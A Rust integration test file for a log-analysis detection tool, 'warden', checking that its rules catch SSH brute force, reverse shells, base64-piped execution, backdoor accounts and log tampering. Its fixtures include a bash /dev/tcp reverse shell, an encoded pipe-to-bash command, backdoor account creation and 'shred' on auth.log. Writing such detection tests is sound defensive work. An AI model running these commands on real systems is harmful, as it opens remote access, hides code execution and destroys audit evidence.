//! Integration tests. Each test builds a tiny synthetic log in a temp file,
//! points a fresh `Engine` at the real `rules/` directory shipped with the
//! project, and asserts the expected rule (and only that rule family)
//! fires. This is as close as we get to testing the actual product
//! behavior end-to-end without mocking anything.

use std::path::PathBuf;
use std::process::Command;

fn bin() -> PathBuf {
    // Cargo puts the test binary's sibling `warden` binary in the same
    // target dir; `env!("CARGO_BIN_EXE_warden")` is the blessed way to find it.
    PathBuf::from(env!("CARGO_BIN_EXE_warden"))
}

fn run_analyze(log_contents: &str) -> String {
    let dir = tempdir();
    let log_path = dir.join("test.log");
    std::fs::write(&log_path, log_contents).unwrap();
    let db_path = dir.join("test.db");

    let output = Command::new(bin())
        .arg("analyze")
        .arg(&log_path)
        .arg("--rules-dir")
        .arg(concat!(env!("CARGO_MANIFEST_DIR"), "/rules"))
        .arg("--db")
        .arg(&db_path)
        .arg("--json")
        .output()
        .expect("failed to run warden binary");

    assert!(
        output.status.success(),
        "warden exited non-zero: {}",
        String::from_utf8_lossy(&output.stderr)
    );
    String::from_utf8_lossy(&output.stdout).to_string()
}

fn tempdir() -> PathBuf {
    let mut dir = std::env::temp_dir();
    let unique = format!(
        "warden-test-{}-{}",
        std::process::id(),
        uuid_ish()
    );
    dir.push(unique);
    std::fs::create_dir_all(&dir).unwrap();
    dir
}

// Avoids pulling in the uuid crate for tests; good enough for unique dirs.
fn uuid_ish() -> u128 {
    std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap()
        .as_nanos()
}

fn now_syslog_ts(offset_secs: i64) -> String {
    use std::time::{SystemTime, UNIX_EPOCH};
    // Cheap-and-cheerful RFC3164-ish timestamp generator good enough for
    // tests: real wall-clock time so the correlation windows behave
    // correctly, without pulling chrono into the test binary.
    let secs = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap()
        .as_secs() as i64
        + offset_secs;
    // Shell out to `date` for correct month/day formatting rather than
    // hand-rolling a calendar.
    let out = Command::new("date")
        .arg("-u")
        .arg("-d")
        .arg(format!("@{secs}"))
        .arg("+%b %e %H:%M:%S")
        .output()
        .expect("date command failed");
    String::from_utf8_lossy(&out.stdout).trim().to_string()
}

#[test]
fn ssh_bruteforce_fires_after_five_failures() {
    let mut log = String::new();
    for i in 0..5 {
        log.push_str(&format!(
            "{} host sshd[100{i}]: Failed password for invalid user root from 10.0.0.9 port {}\n",
            now_syslog_ts(i as i64 * 2),
            40000 + i
        ));
    }
    let out = run_analyze(&log);
    assert!(out.contains("\"rule_id\":\"ssh_bruteforce\""), "output was:\n{out}");
}

#[test]
fn ssh_bruteforce_does_not_fire_below_threshold() {
    let mut log = String::new();
    for i in 0..2 {
        log.push_str(&format!(
            "{} host sshd[100{i}]: Failed password for invalid user root from 10.0.0.9 port {}\n",
            now_syslog_ts(i as i64 * 2),
            40000 + i
        ));
    }
    let out = run_analyze(&log);
    assert!(
        !out.contains("\"rule_id\":\"ssh_bruteforce\"")
            && !out.contains("\"rule_id\":\"ssh_bruteforce_then_success\""),
        "should not have fired yet:\n{out}"
    );
}

#[test]
fn reverse_shell_pattern_detected() {
    let log = format!(
        r#"type=EXECVE msg=audit({}.0:1): uid=1000 auid=1000 user=bob comm="bash" exe="/bin/bash" cmd="bash -i >& /dev/tcp/10.0.0.1/4444 0>&1""#,
        std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap().as_secs()
    );
    let out = run_analyze(&log);
    assert!(out.contains("\"rule_id\":\"reverse_shell_pattern\""), "output was:\n{out}");
}

#[test]
fn base64_decode_pipe_to_shell_detected() {
    let log = format!(
        r#"type=EXECVE msg=audit({}.0:2): uid=1000 auid=1000 user=bob comm="bash" exe="/bin/bash" cmd="echo cGF5bG9hZA== | base64 -d | bash""#,
        std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap().as_secs()
    );
    let out = run_analyze(&log);
    assert!(out.contains("\"rule_id\":\"base64_encoded_exec\""), "output was:\n{out}");
}

#[test]
fn benign_command_does_not_trigger_any_rule() {
    let log = format!(
        "{} host sudo: alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/apt update\n",
        now_syslog_ts(0)
    );
    let out = run_analyze(&log);
    assert!(out.trim().is_empty(), "benign command should not alert:\n{out}");
}

#[test]
fn new_user_account_creation_detected() {
    let log = format!(
        "{} host useradd[500]: new user: name=backdoor, UID=1099, GID=1099, home=/home/backdoor, shell=/bin/bash\n",
        now_syslog_ts(0)
    );
    let out = run_analyze(&log);
    assert!(out.contains("\"rule_id\":\"new_user_account\""), "output was:\n{out}");
}

#[test]
fn privileged_group_add_detected() {
    let log = format!(
        "{} host usermod[501]: add 'backdoor' to group 'sudo'\n",
        now_syslog_ts(0)
    );
    let out = run_analyze(&log);
    assert!(out.contains("\"rule_id\":\"privileged_group_add\""), "output was:\n{out}");
}

#[test]
fn log_tamper_command_detected() {
    let log = format!(
        "{} host sudo: mallory : TTY=pts/0 ; PWD=/var/log ; USER=root ; COMMAND=/usr/bin/shred -u auth.log\n",
        now_syslog_ts(0)
    );
    let out = run_analyze(&log);
    assert!(out.contains("\"rule_id\":\"log_tamper_command\""), "output was:\n{out}");
}
